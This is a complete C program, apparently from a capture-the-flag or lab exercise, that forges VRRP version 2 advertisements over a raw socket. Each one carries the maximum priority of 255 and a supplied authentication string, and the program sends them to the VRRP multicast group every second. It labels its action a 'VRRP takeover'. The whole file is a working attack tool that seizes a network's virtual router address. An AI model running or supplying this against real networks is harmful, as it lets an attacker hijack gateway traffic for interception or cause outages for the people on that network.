#include <arpa/inet.h>
#include <net/if.h>
#include <netinet/ip.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

#define IPPROTO_VRRP 112

static unsigned short csum(const void *data, int len) {
    const unsigned short *p = data;
    unsigned int sum = 0;

    while (len > 1) {
        sum += *p++;
        len -= 2;
    }

    if (len) {
        sum += *(const unsigned char *)p;
    }

    while (sum >> 16) {
        sum = (sum & 0xffff) + (sum >> 16);
    }

    return (unsigned short)(~sum);
}

int main(int argc, char **argv) {
    if (argc != 6) {
        fprintf(stderr, "Usage: %s <iface> <src_ip> <vip> <vrid> <auth>\n", argv[0]);
        fprintf(stderr, "Example: %s eth0 192.168.1.13 192.168.1.1 36 0xhcmus\n", argv[0]);
        return 1;
    }

    const char *iface = argv[1];
    const char *src_ip = argv[2];
    const char *vip = argv[3];
    int vrid = atoi(argv[4]);
    const char *auth = argv[5];

    unsigned char packet[sizeof(struct iphdr) + 20];
    memset(packet, 0, sizeof(packet));

    struct iphdr *ip = (struct iphdr *)packet;
    unsigned char *vrrp = packet + sizeof(struct iphdr);

    ip->ihl = 5;
    ip->version = 4;
    ip->tos = 0xc0;
    ip->tot_len = htons(sizeof(packet));
    ip->id = htons(0x1337);
    ip->ttl = 255;
    ip->protocol = IPPROTO_VRRP;
    inet_pton(AF_INET, src_ip, &ip->saddr);
    inet_pton(AF_INET, "224.0.0.18", &ip->daddr);
    ip->check = csum(ip, sizeof(struct iphdr));

    vrrp[0] = 0x21;              // version 2, advertisement
    vrrp[1] = vrid & 0xff;       // VRID
    vrrp[2] = 255;               // priority cao nhất
    vrrp[3] = 1;                 // one virtual IP
    vrrp[4] = 1;                 // simple text auth
    vrrp[5] = 1;                 // advert interval
    vrrp[6] = 0;
    vrrp[7] = 0;

    inet_pton(AF_INET, vip, vrrp + 8);

    unsigned char authbuf[8];
    memset(authbuf, 0, sizeof(authbuf));
    strncpy((char *)authbuf, auth, 8);
    memcpy(vrrp + 12, authbuf, 8);

    unsigned short vc = csum(vrrp, 20);
    memcpy(vrrp + 6, &vc, 2);

    int s = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (s < 0) {
        perror("socket");
        return 1;
    }

    int one = 1;
    if (setsockopt(s, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) {
        perror("IP_HDRINCL");
        return 1;
    }

    if (setsockopt(s, SOL_SOCKET, SO_BINDTODEVICE, iface, strlen(iface)) < 0) {
        perror("SO_BINDTODEVICE");
        return 1;
    }

    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    inet_pton(AF_INET, "224.0.0.18", &dst.sin_addr);

    printf("[*] sending VRRP takeover: iface=%s src=%s vip=%s vrid=%d auth=%s\n",
           iface, src_ip, vip, vrid, auth);

    while (1) {
        if (sendto(s, packet, sizeof(packet), 0, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
            perror("sendto");
        }
        sleep(1);
    }

    return 0;
}